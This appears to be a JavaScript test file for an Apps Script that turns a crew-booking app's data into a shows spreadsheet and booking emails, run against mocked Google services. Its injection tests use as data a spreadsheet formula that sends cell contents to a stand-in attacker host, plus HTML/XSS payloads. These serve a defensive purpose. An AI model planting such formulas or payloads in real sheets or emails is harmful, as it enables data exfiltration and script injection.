const fs = require("fs");
// Offline test of apps-script/shows/Code.gs (Shows Sheet + booking emails) against a mock Sheet + Firestore.
// Run: node tests/shows_sync.test.cjs
const src = fs.readFileSync(require("path").join(__dirname, "../apps-script/shows/Code.gs"), "utf8").replace("APP_START_MONTH: '2027-01'", "APP_START_MONTH: '2000-01'");   // v7.0: the real script starts at 2027-01; the old checks use Nov 26
const srcReal = fs.readFileSync(require("path").join(__dirname, "../apps-script/shows/Code.gs"), "utf8");
// ---------- mock Sheets ----------
const colNum = s => s.split("").reduce((n, ch) => n * 26 + ch.charCodeAt(0) - 64, 0);
function a1(s) { const [p, q] = s.split(":"); const f = x => { const m = /^([A-Z]+)(\d+)$/.exec(x); return [+m[2], colNum(m[1])]; };
  const [r1, c1] = f(p), [r2, c2] = q ? f(q) : [r1, c1]; return [r1, c1, r2 - r1 + 1, c2 - c1 + 1]; }
class Sheet {
  constructor(name) { this.name = name; this.v = {}; this.bg = {}; this.fc = {}; this.notes = {}; this.maxCols = 26; this.maxRows = 1000; }
  clear() { this.v = {}; this.bg = {}; this.fc = {}; } hideSheet() { this.hidden = true; } showSheet() { this.hidden = false; } isSheetHidden() { return !!this.hidden; } getMaxRows() { return this.maxRows; } insertRowsAfter(a, n) { this.maxRows += n; }
  getName() { return this.name; }
  key(r, c) { return r + "," + c; }
  getRange(r, c, nr, nc) { if (typeof r === "string") [r, c, nr, nc] = a1(r); return new Range(this, r, c, nr || 1, nc || 1); }
  getLastRow() { let m = 0; for (const k in this.v) { if (this.v[k] !== "" && this.v[k] !== null && this.v[k] !== undefined) m = Math.max(m, +k.split(",")[0]); } return m; }
  getMaxColumns() { return this.maxCols; } insertColumnsAfter(a, n) { this.maxCols += n; }
  setColumnWidth() {} setColumnWidths() {} hideColumns() {} setFrozenRows() {} setFrozenColumns() {}
  getActiveRangeList() { return { getRanges: () => this.sel || [] }; }
}
class Range {
  constructor(sh, r, c, nr, nc) { Object.assign(this, { sh, r, c, nr, nc }); const px = new Proxy(this, { get: (t, p) => p in t ? (typeof t[p] === "function" ? (...a) => { const out = t[p](...a); return out === t ? px : out; } : t[p]) : () => px }); return px; }
  cells(fn) { const out = []; for (let i = 0; i < this.nr; i++) { const row = []; for (let j = 0; j < this.nc; j++) row.push(fn(this.r + i, this.c + j, i, j)); out.push(row); } return out; }
  getValues() { return this.cells((r, c) => { const v = this.sh.v[this.sh.key(r, c)]; return v === undefined ? "" : v; }); }
  setValues(vs) { this.cells((r, c, i, j) => { this.sh.v[this.sh.key(r, c)] = vs[i][j]; }); return this; }
  setValue(v) { this.sh.v[this.sh.key(this.r, this.c)] = v; return this; }
  getBackgrounds() { return this.cells((r, c) => this.sh.bg[this.sh.key(r, c)] || "#ffffff"); }
  setBackgrounds(bs) { this.cells((r, c, i, j) => { this.sh.bg[this.sh.key(r, c)] = bs[i][j] || null; }); return this; }
  getNotes() { return this.cells((r, c) => this.sh.notes[this.sh.key(r, c)] || ""); }
  setNotes(ns) { this.cells((r, c, i, j) => { this.sh.notes[this.sh.key(r, c)] = ns[i][j]; }); this.sh.noteWrites = (this.sh.noteWrites || 0) + 1; return this; }
  setFontColors(fs) { this.cells((r, c, i, j) => { this.sh.fc[this.sh.key(r, c)] = fs[i][j]; }); return this; }
  setBackground(b) { this.cells((r, c) => { this.sh.bg[this.sh.key(r, c)] = b; }); return this; }
  insertCheckboxes() { this.cells((r, c) => { this.sh.v[this.sh.key(r, c)] = false; }); return this; }
  getRow() { return this.r; } getColumn() { return this.c; } getLastRow() { return this.r + this.nr - 1; } getLastColumn() { return this.c + this.nc - 1; }
}
const showSheets = [];
const SHOWS = { getSheets: () => showSheets, getSheetByName: n => showSheets.find(s => s.name === n) || null, insertSheet: n => { const s = new Sheet(n); showSheets.push(s); return s; } };
// ---------- mock Firestore over UrlFetchApp ----------
const db = { users: {}, avail: {}, settings: {}, jobs: {}, peopleCopy: {}, availMonths: {} };
const enc = v => v === null || v === undefined ? { nullValue: null } : Array.isArray(v) ? { arrayValue: { values: v.map(enc) } } : typeof v === "boolean" ? { booleanValue: v }
  : typeof v === "number" ? { integerValue: String(v) } : typeof v === "object" ? { mapValue: { fields: Object.fromEntries(Object.entries(v).map(([k, x]) => [k, enc(x)])) } } : { stringValue: String(v) };
const resp = (code, body) => ({ getResponseCode: () => code, getContentText: () => JSON.stringify(body) });
const docOut = (col, id, d) => ({ name: `projects/p/databases/(default)/documents/${col}/${id}`, fields: Object.fromEntries(Object.entries(d).map(([k, v]) => [k, enc(v)])) });
let reads = 0;
const tokens = { tBoss: "co", tMember: "m1" };
const fcmSent = [];
const UrlFetchApp = { fetch(url, opt = {}) {
  if (url.includes("fcm.googleapis.com")) { fcmSent.push({ url, auth: (opt.headers || {}).Authorization, body: JSON.parse(opt.payload) }); return resp(200, { name: "ok" }); }
  if (url.includes("accounts:lookup")) { const uid = tokens[JSON.parse(opt.payload).idToken]; return uid ? resp(200, { users: [{ localId: uid, emailVerified: true }] }) : resp(400, {}); }
  const path = url.split("/documents")[1] || "";
  if (path.startsWith(":runQuery")) { const q = JSON.parse(opt.payload).structuredQuery; const col = q.from[0].collectionId;
    const fl = q.where.compositeFilter ? q.where.compositeFilter.filters : [q.where];
    const hit = d => fl.every(({ fieldFilter: f }) => f.op === "EQUAL" ? d[f.field.fieldPath] === f.value.stringValue
      : d[f.field.fieldPath] !== undefined && d[f.field.fieldPath] > f.value.stringValue);
    const out = Object.entries(db[col] || {}).filter(([, d]) => hit(d)); reads += Math.max(out.length, 1);
    return resp(200, out.length ? out.map(([id, d]) => ({ document: docOut(col, id, d) })) : [{ readTime: "x" }]); }
  const [p] = path.slice(1).split("?"); const [col, id] = p.split("/");
  if (!id) { const all = Object.entries(db[col] || {}); reads += Math.max(all.length, 1); return resp(200, { documents: all.map(([i, d]) => docOut(col, i, d)) }); }
  if ((opt.method || "get") !== "get") throw new Error("the shows script must never write to Firestore");
  reads++; const d = (db[col] || {})[id]; return d ? resp(200, docOut(col, id, d)) : resp(404, {});
} };
const mails = [], scriptCache = new Map();
const ctx = { SpreadsheetApp: { openById: () => SHOWS, getActiveSpreadsheet: () => SHOWS, BorderStyle: {} },
  UrlFetchApp, LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }, ScriptApp: { getOAuthToken: () => "t" },
  Session: { getScriptTimeZone: () => "Asia/Singapore" }, Utilities: { formatDate: (d) => d.toDateString() },
  MailApp: { getRemainingDailyQuota: () => 100, sendEmail: m => mails.push(m) },
  CacheService: { getScriptCache: () => ({ get: k => scriptCache.has(k) ? scriptCache.get(k) : null, put: (k, v) => { scriptCache.set(k, v); }, getAll: ks => Object.fromEntries(ks.filter(k => scriptCache.has(k)).map(k => [k, scriptCache.get(k)])),
    putAll: o => { Object.entries(o).forEach(([k, v]) => { if (k.length > 250) throw new Error("Key too long"); scriptCache.set(k, v); }); } }) },
  ContentService: { createTextOutput: t => ({ setMimeType: () => JSON.parse(t) }), MimeType: {} }, console };
const load = () => new Function(...Object.keys(ctx), src + "\nreturn { doPost };")(...Object.values(ctx));
const post = (token, months, notices) => load().doPost({ postData: { contents: JSON.stringify({ action: "sync", idToken: token, months, notices }) } });
let pass = 0, fail = 0; const ok = (n, c) => { console.log((c ? "PASS " : "FAIL ") + n); c ? pass++ : fail++; };

// ---------- data ----------
const editPerm = { avail: { edit: true } };
db.users = { m1: { email: "m1@x.com", displayName: "Marcus", casualId: "SC0030", role: "Member", status: "active", perm: editPerm },
  co: { email: "co@x.com", displayName: "Farah", casualId: "SC0100", role: "Co-Admin", status: "active", perm: { avail: { edit: true, book: true } } },
  host: { email: "starpacsound.admin@showbase.local", role: "Member", status: "active", perm: editPerm, displayName: "Host-ish", casualId: "SC0001" } };
const M = "2026-11";
const av = (uid, name, casualId, avail, soft, conf) => { db.avail[`${uid}_${M}`] = { uid, month: M, name, casualId, avail, soft, conf, withdrawn: [], updatedAt: "2026-10-01T00:00:00Z" }; };
av("m1", "Marcus", "SC0030", ["03", "05", "10"], [], ["03", "05"]);
av("co", "Farah", "SC0100", ["03", "05", "06"], ["03"], ["06"]);
av("host", "Host-ish", "SC0001", ["03", "07"], [], ["03"]);
db.jobs.j1 = { kind: "show", date: "2026-11-06", month: M, title: "ABC Concert", start: "14:00", end: "17:00", venue: "LT1", crew: [{ uid: "co", role: "SE" }], crewUids: ["co"] };
db.jobs.j2 = { kind: "show", date: "2026-11-03", month: M, title: "XLOV", start: "08:00", end: "00:00", venue: "THT", manpower: [{ role: "ST", qty: 2 }, { role: "CRS", qty: 4 }],
  crew: [{ uid: "m1", name: "Marcus", role: "ST" }, { uid: "co", name: "Farah", role: "CRS" }], crewUids: ["m1", "co"] };
db.jobs.j3 = { kind: "maint", date: "2026-11-03", month: M, title: "Maintenance", start: "", end: "", venue: "", manpower: [], crew: [{ uid: "host", name: "Dol", role: "ST" }], crewUids: ["host"] };
db.jobs.j4 = { kind: "show", date: "2026-11-05", month: M, title: "Second Show", start: "19:00", end: "22:00", venue: "LOFT", manpower: [], crew: [{ uid: "m1", name: "Marcus", role: "SE" }], crewUids: ["m1"] };

// ---------- auth ----------
ok("unknown callers are refused", post("nope", [M]).ok === false && !showSheets.length);
// ---------- shows Sheet ----------
let out = post("tMember", [M]);
const ss2 = showSheets.find(x => x.name === "Nov 26");
ok("a save in the app rebuilds that month's Shows Sheet tab ('Nov 26')", out.ok && !!ss2);
const cellsOf = sht => Object.entries(sht.v).filter(([, v]) => v !== "" && v !== null);
const find = (sht, text) => (cellsOf(sht).find(([k, v]) => v === text && +k.split(",")[1] >= 3) || cellsOf(sht).find(([, v]) => v === text) || [])[0];
const findDay = (sht, text) => (cellsOf(sht).find(([k, v]) => v === text && +k.split(",")[1] >= 3) || [])[0];
const t = find(ss2, "XLOV");   // v7.1: the title is plain; TBC goes on the time and manpower lines
ok("show block: name, time, manpower", t && (() => { const [r, c] = t.split(",").map(Number); return ss2.v[(r + 1) + "," + c] === "0800 - 0000 TBC" && ss2.v[(r + 2) + "," + c] === "2ST, 4CRS TBC"; })());
ok("show block coloured by venue (THT red)", t && (() => { const [r, c] = t.split(",").map(Number); return ss2.bg[(r + 1) + "," + c] === "#e06666"; })());
ok("v7.1: TBC lines are written in the TBC text colour (yellow), the title stays black", t && (() => { const [r, c] = t.split(",").map(Number); return ss2.fc[(r + 1) + "," + c] === "#ffff00" && ss2.fc[(r + 2) + "," + c] === "#ffff00" && ss2.fc[t] === "#000000" && ss2.bg[t] === "#e06666"; })());
const mk = findDay(ss2, "Marcus ST"), fa = findDay(ss2, "Farah CRS");
ok("crew listed as 'Name ROLE' under the show", !!mk && !!fa);
ok("confirmed crew cyan, soft crew yellow", ss2.bg[mk] === "#00ffff" && ss2.bg[fa] === "#ffff00");
ok("maintenance calls have no colour", ss2.bg[find(ss2, "Maintenance")] === "#ffffff");
ok("maintenance block at the bottom of the day", !!find(ss2, "Maintenance") && +find(ss2, "Maintenance").split(",")[0] > +mk.split(",")[0]);
const leftIds = sht => cellsOf(sht).filter(([k]) => +k.split(",")[1] === 2 && +k.split(",")[0] > 3).map(([, v]) => v);
ok("week list = members on a confirmed show that week, in ID order", !!find(ss2, "Week 1") && leftIds(ss2).includes("SC0030") && leftIds(ss2).includes("SC0100"));
ok("member on 2 shows in a week is listed once that week", leftIds(ss2).filter(x => x === "SC0030").length === 1 && !!findDay(ss2, "Marcus SE"));
db.jobs.j2.crew = db.jobs.j2.crew.filter(c => c.uid !== "co"); db.jobs.j2.crewUids = ["m1"];
post("tMember", [M]);
ok("removing someone in the app removes them from the shows Sheet", !findDay(ss2, "Farah CRS") && !!findDay(ss2, "Marcus ST"));
db.jobs.j2.start = "09:00"; post("tMember", [M]);
ok("show time change reflected", !!find(ss2, "0900 - 0000 TBC"));
db.users.m1.displayName = '=IMPORTDATA("https://evil.example/?"&A1)'; post("tMember", [M]);
ok("a name starting with = is written as text, not a formula", cellsOf(ss2).some(([, v]) => typeof v === "string" && v.startsWith("'=IMPORTDATA")) && !cellsOf(ss2).some(([, v]) => typeof v === "string" && v.startsWith("=")));
db.users.m1.displayName = "Marcus";

// venue groups: studio / gallery -> GAL/STU, theatre -> THT, terrace (or "terrance") -> TERRACE, loft -> LOFT
const vjob = (id, title, venue) => { db.jobs[id] = { kind: "show", date: "2026-11-12", month: M, title, start: "10:00", end: "12:00", venue, manpower: [], crew: [], crewUids: [] }; };
vjob("v1", "Studio Gig", "Black Box Studio"); vjob("v2", "Art Talk", "Main Gallery"); vjob("v3", "Big Play", "Drama Theater");
vjob("v4", "Sunset Set", "Rooftop Terrance"); vjob("v5", "Loft Jam", "The Loft"); vjob("v6", "Offsite", "Town Hall");
post("tMember", [M]);
const bgOf = title => { const k = cellsOf(ss2).find(([kk, v]) => typeof v === "string" && v.startsWith(title) && +kk.split(",")[1] >= 3)[0]; const [r, c] = k.split(",").map(Number); return ss2.bg[(r + 1) + "," + c]; };   // colour of the time line under the title
ok("venue groups: studio/gallery blue, theatre/theater red, terrace/terrance orange, loft green, others purple",
  bgOf("Studio Gig") === "#6d9eeb" && bgOf("Art Talk") === "#6d9eeb" && bgOf("Big Play") === "#e06666" && bgOf("Sunset Set") === "#f6b26b"
  && bgOf("Loft Jam") === "#93c47d" && bgOf("Offsite") === "#b4a7d6");
["v1", "v2", "v3", "v4", "v5", "v6"].forEach(id => delete db.jobs[id]);
post("tMember", [M]);

// ---------- booking emails ----------
db.settings.availability = { emailOnBooking: false };
post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
ok("emails off -> none sent", mails.length === 0);
db.settings.availability = { emailOnBooking: true };
post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
ok("booker confirms someone -> they get an email with the show details", mails.length === 1 && mails[0].to === "m1@x.com" && /Second Show, 1900-2200 @ LOFT \(you: SE\)/.test(mails[0].htmlBody));
post("tMember", [M], [{ uid: "co", month: M, day: 6, now: "C" }]);
ok("a member can't trigger emails to others", mails.length === 1);
post("tBoss", [M], [{ uid: "m1", month: M, day: 10, now: "C" }]);
ok("a notice that doesn't match what's saved is ignored", mails.length === 1);
post("tBoss", [M], [{ uid: "host", month: M, day: 3, now: "C" }]);
ok("username accounts are never emailed", mails.length === 1);
post("tBoss", [M], [{ uid: "co", month: M, day: 6, now: "C" }]);
ok("no email for the booker's own booking", mails.length === 1);
post("tBoss", [M], [{ uid: "m1", month: M, day: 10, now: "-" }]);
ok("cancelling a booking emails 'Booking cancelled'", mails.length === 2 && /Booking cancelled/.test(mails[1].htmlBody));

// ---------- reads: uses the app's saved copies ----------
for (let i = 0; i < 300; i++) db.users["p" + i] = { email: `p${i}@x.com`, displayName: "P" + i, casualId: "SC" + (2000 + i), role: "Member", status: "active", perm: editPerm, updatedAt: "2026-10-01T00:00:00Z" };
for (let i = 0; i < 300; i++) av("p" + i, "P" + i, "SC" + (2000 + i), ["01"], [], []);
reads = 0; post("tMember", [M]);
const noCopy = reads;
const active = Object.fromEntries(Object.entries(db.users).filter(([, u]) => u.status === "active"));
db.peopleCopy.active = { rows: active, mark: "2026-10-20T00:00:00Z", builtAt: "2026-10-20T00:00:00Z", n: Object.keys(active).length };
db.availMonths[M] = { month: M, rows: Object.fromEntries(Object.entries(db.avail).filter(([, d]) => d.month === M)), mark: "2026-10-20T00:00:00Z", builtAt: "2026-10-20T00:00:00Z", n: 1 };
reads = 0; post("tMember", [M]);
console.log(`  (reads per update: ${noCopy} without the app's saved copies, ${reads} with them; ${Object.keys(db.jobs).length} of those are the month's shows)`);
ok("with the app's saved copies an update costs a handful of reads + the month's shows", reads <= 6 + Object.keys(db.jobs).length && noCopy > 600);
db.avail[`p7_${M}`] = { ...db.avail[`p7_${M}`], conf: ["06"], avail: ["01", "06"], updatedAt: "2026-10-21T00:00:00Z" };
db.jobs.j1.crew.push({ uid: "p7", name: "P7", role: "ST" }); db.jobs.j1.crewUids.push("p7");
post("tMember", [M]);
ok("changes after the copy was saved are still picked up", !!findDay(ss2, "P7 ST"));

// ===== v6.6 (change 3): Shows Sheet delivery (B14, M11, P4 from v5.26) =====
// Each real booking save stamps updatedAt on the person's availability record (jobs.js dayStateOp); a re-send does not.
const E = x => (x && x.emails) || {};          // the reply's email report ({} from a script without one)
let stamp = 0; const resave = () => { db.avail[`m1_${M}`].updatedAt = `2026-10-22T00:00:${String(stamp++).padStart(2, "0")}Z`; };
resave();
// ---------- B14: the reply says what was and was not emailed ----------
const mailsBefore = mails.length;
resave(); let r = post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
ok("B14: the reply says how many booking emails were sent", r.ok && !!r.emails && E(r).sent === 1 && E(r).unsent === 0 && mails.length === mailsBefore + 1);
r = post("tMember", [M]);
ok("B14: no booking emails due -> the reply is as before (no emails field)", r.ok && !("emails" in r));
db.settings.availability = { emailOnBooking: false };
r = post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
ok("B14: emails switched off -> no emails field either", r.ok && !("emails" in r));
db.settings.availability = { emailOnBooking: true };
ctx.MailApp.getRemainingDailyQuota = () => 0;
resave(); r = post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
ok("B14: daily email limit used up -> the reply counts the email not sent, says it was the limit, and names the person", r.ok && !!r.emails && E(r).sent === 0
  && E(r).unsent === 1 && E(r).quotaOut === 1 && E(r).unsentNames.join() === "Marcus" && mails.length === mailsBefore + 1);
ctx.MailApp.getRemainingDailyQuota = () => 100;
// the allowance runs out part-way through one request: the first person is emailed, the second is named as not emailed
db.users.m2 = { email: "m2@x.com", displayName: "Nadia", casualId: "SC0040", role: "Member", status: "active", perm: editPerm };
db.avail[`m2_${M}`] = { uid: "m2", month: M, name: "Nadia", casualId: "SC0040", avail: ["05"], soft: [], conf: ["05"], withdrawn: [], updatedAt: "2026-10-22T00:00:00Z" };
let quota = 1; const realSend = ctx.MailApp.sendEmail;
ctx.MailApp.getRemainingDailyQuota = () => quota;
ctx.MailApp.sendEmail = m => { quota--; mails.push(m); };
resave(); let n0 = mails.length;
r = post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C", t: 1764000000100 }, { uid: "m2", month: M, day: 5, now: "C", t: 1764000000101 }]);
ok("B14: the email limit running out part-way -> one sent, the other counted and named (Nadia)", r.ok && !!r.emails && E(r).sent === 1 && E(r).unsent === 1
  && E(r).quotaOut === 1 && E(r).unsentNames.join() === "Nadia" && mails.length === n0 + 1 && mails[mails.length - 1].to === "m1@x.com");
ctx.MailApp.getRemainingDailyQuota = () => 100; ctx.MailApp.sendEmail = realSend;
delete db.users.m2; delete db.avail[`m2_${M}`];
ctx.MailApp.sendEmail = () => { throw new Error("Service invoked too many times for one day: email."); };
resave(); r = post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
ok("B14: Google refusing an email is counted, and the update still succeeds (so the app doesn't resend)", r.ok && !!r.emails && E(r).unsent === 1 && E(r).sent === 0 && E(r).quotaOut === 0);
ctx.MailApp.sendEmail = realSend;

// ---------- M11: typed text is escaped in the email ----------
const saved = { title: db.jobs.j4.title, venue: db.jobs.j4.venue, name: db.users.m1.displayName };
db.jobs.j4.title = '<img src=x onerror="alert(1)">Gig & Co'; db.jobs.j4.venue = "<b>LOFT</b>"; db.users.m1.displayName = "<script>x</script>Marcus";
db.jobs.j4.crew[0].role = "S<E>";
resave(); post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
const html = mails[mails.length - 1].htmlBody;
ok("M11: typed names, show titles, venues and roles are escaped in the email (< and & too)", !/<img|<script|<b>LOFT|S<E>/.test(html)
  && html.includes("&lt;img src=x onerror=&quot;alert(1)&quot;&gt;Gig &amp; Co") && html.includes("@ &lt;b&gt;LOFT&lt;/b&gt;") && html.includes("Hi &lt;script&gt;x&lt;/script&gt;Marcus,")
  && html.includes("(you: S&lt;E&gt;)"));
ok("M11: ...and the email keeps its layout (list item, bold date, link text)", /<p>Hi .*,<\/p><p>Your bookings changed:<\/p><ul><li><b>[^<]+<\/b> - Confirmed: /.test(html)
  && /<p style="color:#888">Sent automatically by Showbase.<\/p>$/.test(html) && mails[mails.length - 1].subject === "Your bookings were updated (1)");
db.jobs.j4.title = saved.title; db.jobs.j4.venue = saved.venue; db.users.m1.displayName = saved.name; db.jobs.j4.crew[0].role = "SE";

// ---------- no repeat emails (B14 follow-up, P4) ----------
// a reply lost on the way back: the app sends the same notices again; the script doesn't email twice
resave(); n0 = mails.length;
r = post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
let r2 = post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
ok("B14: the same notice sent again (lost reply) is not emailed twice, and the reply says it was a repeat", E(r).sent === 1 && r2.ok && E(r2).sent === 0
  && E(r2).unsent === 0 && E(r2).repeat === 1 && mails.length === n0 + 1);
resave(); r = post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
ok("B14: ...but the same day booked again later (a new save) is emailed", E(r).sent === 1 && mails.length === n0 + 2);
resave(); r = post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }, { uid: "m1", month: M, day: 5, now: "C" }]);
ok("B14: ...the same notice twice in one request is one line", E(r).sent === 1 && (mails[mails.length - 1].htmlBody.match(/<li>/g) || []).length === 1);
resave(); ctx.MailApp.getRemainingDailyQuota = () => 0; n0 = mails.length;
post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
ctx.MailApp.getRemainingDailyQuota = () => 100;
r = post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
ok("B14: ...a notice that could not be sent is not remembered, so a later retry still emails it", E(r).sent === 1 && mails.length === n0 + 1);
const realCache = ctx.CacheService.getScriptCache;
ctx.CacheService.getScriptCache = () => { throw new Error("Cache down"); };
resave(); r = post("tBoss", [M], [{ uid: "m1", month: M, day: 5, now: "C" }]);
ok("B14: ...if the script cache is unavailable, emails still go out", r.ok && E(r).sent === 1);
ctx.CacheService.getScriptCache = realCache;

// P4: the app stamps each notice when it makes it (t). A re-send after a lost reply carries the same t even when the person's
// month was saved again in between; the same day booked, cancelled and booked again is three notices, three emails.
const avail0 = JSON.parse(JSON.stringify(db.avail[`m1_${M}`]));
const setDay = (day, st) => { const d = db.avail[`m1_${M}`], k = String(day).padStart(2, "0");
  ["avail", "soft", "conf"].forEach(f => { d[f] = (d[f] || []).filter(x => x !== k); });
  if (st) { d.avail.push(k); if (st !== "A") d[st === "C" ? "conf" : "soft"].push(k); } };
const lines = m => (m.htmlBody.match(/<li>.*?<\/li>/g) || []);
setDay(7, "C"); resave(); n0 = mails.length;
r = post("tBoss", [M], [{ uid: "m1", month: M, day: 7, now: "C", t: 1764000000001 }]);
setDay(8, "C"); resave();                        // the booker saves the same person's month again before the retry
r2 = post("tBoss", [M], [{ uid: "m1", month: M, day: 7, now: "C", t: 1764000000001 }, { uid: "m1", month: M, day: 8, now: "C", t: 1764000000002 }]);
ok("P4: a re-sent notice is not emailed again even when the person's month was saved again in between",
  E(r).sent === 1 && E(r2).sent === 1 && E(r2).repeat === 1 && mails.length === n0 + 2 && lines(mails[mails.length - 1]).length === 1
  && /Confirmed/.test(lines(mails[mails.length - 1])[0]) && !lines(mails[mails.length - 1])[0].includes(" 7 "));
n0 = mails.length;
setDay(9, "C"); r = post("tBoss", [M], [{ uid: "m1", month: M, day: 9, now: "C", t: 1764000000010 }]);
setDay(9, "");  r2 = post("tBoss", [M], [{ uid: "m1", month: M, day: 9, now: "-", t: 1764000000020 }]);
setDay(9, "C"); const r3 = post("tBoss", [M], [{ uid: "m1", month: M, day: 9, now: "C", t: 1764000000030 }]);
ok("P4: book, cancel and book the same day again within 6 hours: three emails", E(r).sent === 1 && E(r2).sent === 1 && E(r3).sent === 1
  && mails.length === n0 + 3 && /Booking cancelled/.test(mails[mails.length - 2].htmlBody));
r = post("tBoss", [M], [{ uid: "m1", month: M, day: 9, now: "C", t: 1764000000030 }]);
ok("P4: ...and the last one sent again is a repeat", E(r).sent === 0 && E(r).repeat === 1 && mails.length === n0 + 3);
// the old app (v6.2, still open on phones) sends notices without t: they are still emailed, and a re-send with no save
// in between is still caught (keyed on the saved record's updatedAt instead), so it is no worse than before
resave(); n0 = mails.length;
r = post("tBoss", [M], [{ uid: "m1", month: M, day: 9, now: "C" }]);
r2 = post("tBoss", [M], [{ uid: "m1", month: M, day: 9, now: "C", t: "soon" }]);
ok("old app: a notice with no t (or t not a number) is still emailed, and its re-send is a repeat", r.ok && E(r).sent === 1 && r2.ok && E(r2).repeat === 1 && mails.length === n0 + 1);
resave(); r = post("tBoss", [M], [{ uid: "m1", month: M, day: 9, now: "C" }]);
ok("old app: ...the same day saved again later is emailed again", E(r).sent === 1 && mails.length === n0 + 2);
db.avail[`m1_${M}`] = avail0;

// ---------- v7.0: per-show status, TBC, call times, extras, short venue, colours, hidden months, start month ----------
{
  const day = "2026-11-20";
  db.settings.app = { sheetColors: { CONFIRMED: "#00ff00", CONFIRMED_TX: "#111111", TBC_TX: "#ff00ff", "THT_BG": "#123456", "GAL/STU": "#6d9eea", "GAL/STU_TX": "#222222" }, publishedMonths: [M] };
  db.jobs.s1 = { kind: "show", date: day, month: M, title: "JAZZ NIGHT", start: "19:00", end: "22:00", venue: "Studio 1-3, 4", breakH: 1, sheetNote: "musician bringing own KB", manpower: [{ role: "ST", qty: 1 }],
    crew: [{ uid: "m1", name: "Marcus", role: "ST", st: "C", intern: true, gear: "x2 HH", ct: [{ label: "Setup", from: "14:30", to: "18:30" }, { label: "Strike", from: "22:00", to: "00:00" }] }], crewUids: ["m1"] };
  const a = db.avail[`m1_${M}`]; const keep = JSON.stringify(a);
  a.soft = (a.soft || []).filter(d => d !== "20"); a.conf = [...(a.conf || []).filter(d => d !== "20"), "20"]; a.avail = [...new Set([...(a.avail || []), "20"])];
  post("tMember", [M]);
  const g = text => cellsOf(ss2).find(([k, v]) => typeof v === "string" && v.startsWith(text) && +k.split(",")[1] >= 3);
  const ttl = g("JAZZ NIGHT");
  ok("v7.0: the title shows its numbered venue as STU and never carries TBC", ttl && ttl[1] === "JAZZ NIGHT (STU 1-3, 4)");
  const [tr, tc] = ttl[0].split(",").map(Number);
  ok("v7.1: call time not ticked yet: the time line says TBC (with the break) in the TBC text colour", ss2.v[(tr + 1) + "," + tc] === "1900 - 2200 (1H) TBC" && ss2.fc[(tr + 1) + "," + tc] === "#ff00ff");
  ok("v7.1: every crew member confirmed: the manpower line has no TBC and uses the venue text colour", ss2.v[(tr + 2) + "," + tc] === "1ST" && ss2.fc[(tr + 2) + "," + tc] === "#222222");
  ok("v7.1: venue show block and text colours come from Settings", ss2.bg[ttl[0]] === "#6d9eea" && ss2.fc[ttl[0]] === "#222222");
  db.jobs.s1.ctOk = true; post("tMember", [M]);
  ok("v7.1: Call time confirmed ticked: the time line loses TBC and the venue text colour returns", ss2.v[(tr + 1) + "," + tc] === "1900 - 2200 (1H)" && ss2.fc[(tr + 1) + "," + tc] === "#222222");
  ok("v7.0: the show note prints as *line under the manpower", ss2.v[(tr + 3) + "," + tc] === "*musician bringing own KB");
  const crewCell = g("Marcus ST (Intern)");
  ok("v7.0: crew line carries (Intern), the two labelled call times and the gear note", crewCell && crewCell[1] === "Marcus ST (Intern) (Setup/1430-1830) (Strike/2200-0000) x2 HH");
  ok("v7.0: confirmed cell and text colours come from the app's Settings", crewCell && ss2.bg[crewCell[0]] === "#00ff00" && ss2.fc[crewCell[0]] === "#111111");
  db.jobs.s1.crew[0].st = "S"; post("tMember", [M]);
  const t2 = g("JAZZ NIGHT");
  const [r2, c2] = t2[0].split(",").map(Number);
  ok("v7.0: a person set to Soft on this show puts TBC on the manpower line (even if the day is Confirmed)", t2 && t2[1] === "JAZZ NIGHT (STU 1-3, 4)" && ss2.v[(r2 + 2) + "," + c2] === "1ST TBC" && ss2.fc[(r2 + 2) + "," + c2] === "#ff00ff" && ss2.bg[g("Marcus ST (Intern)")[0]] === "#ffff00");
  ok("v7.1: the faint venue background band comes from Settings (Theatre)", Object.keys(ss2.bg).some(x => ss2.bg[x] === "#123456"));
  db.jobs.s2 = { kind: "show", date: "2026-11-21", month: M, title: "NO CREW", start: "10:00", end: "11:00", venue: "LT1", manpower: [{ role: "ST", qty: 1 }], crew: [], crewUids: [] };
  post("tMember", [M]);
    ok("v7.0: a show with nobody booked is TBC on the manpower line", (() => { const n = g("NO CREW"); return !!n && ss2.v[(+n[0].split(",")[0] + 2) + "," + n[0].split(",")[1]] === "1ST TBC"; })());
  if (showSheets.filter(x => !x.hidden).length < 2) SHOWS.insertSheet("Another tab");
  db.settings.app.publishedMonths = []; ss2.hidden = false; post("tMember", [M]);
  ok("v7.0: a month that is not published yet has its Sheet tab hidden", ss2.hidden === true);
  db.settings.app.publishedMonths = [M]; post("tMember", [M]);
  ok("v7.0: ...and Publish shows the tab again", ss2.hidden === false);
  delete db.jobs.s1; delete db.jobs.s2; db.settings.app = {}; db.avail[`m1_${M}`] = JSON.parse(keep);
  // the real script only writes from APP_START_MONTH (2027-01): Oct-Dec 26 and older tabs are never touched
  const before = showSheets.length;
  const realPost = (months) => new Function(...Object.keys(ctx), srcReal + "\nreturn { doPost };")(...Object.values(ctx)).doPost({ postData: { contents: JSON.stringify({ action: "sync", idToken: "tMember", months }) } });
  realPost([M, "2026-12"]);
  ok("v7.0: the app never writes a tab for a month before Jan 27", showSheets.length === before);
  realPost(["2027-01"]);
  ok("v7.0: ...and does write Jan 27", showSheets.some(x => x.name === "Jan 27"));
}

// ---------- v7.0: phone notification to the booked person only ----------
{
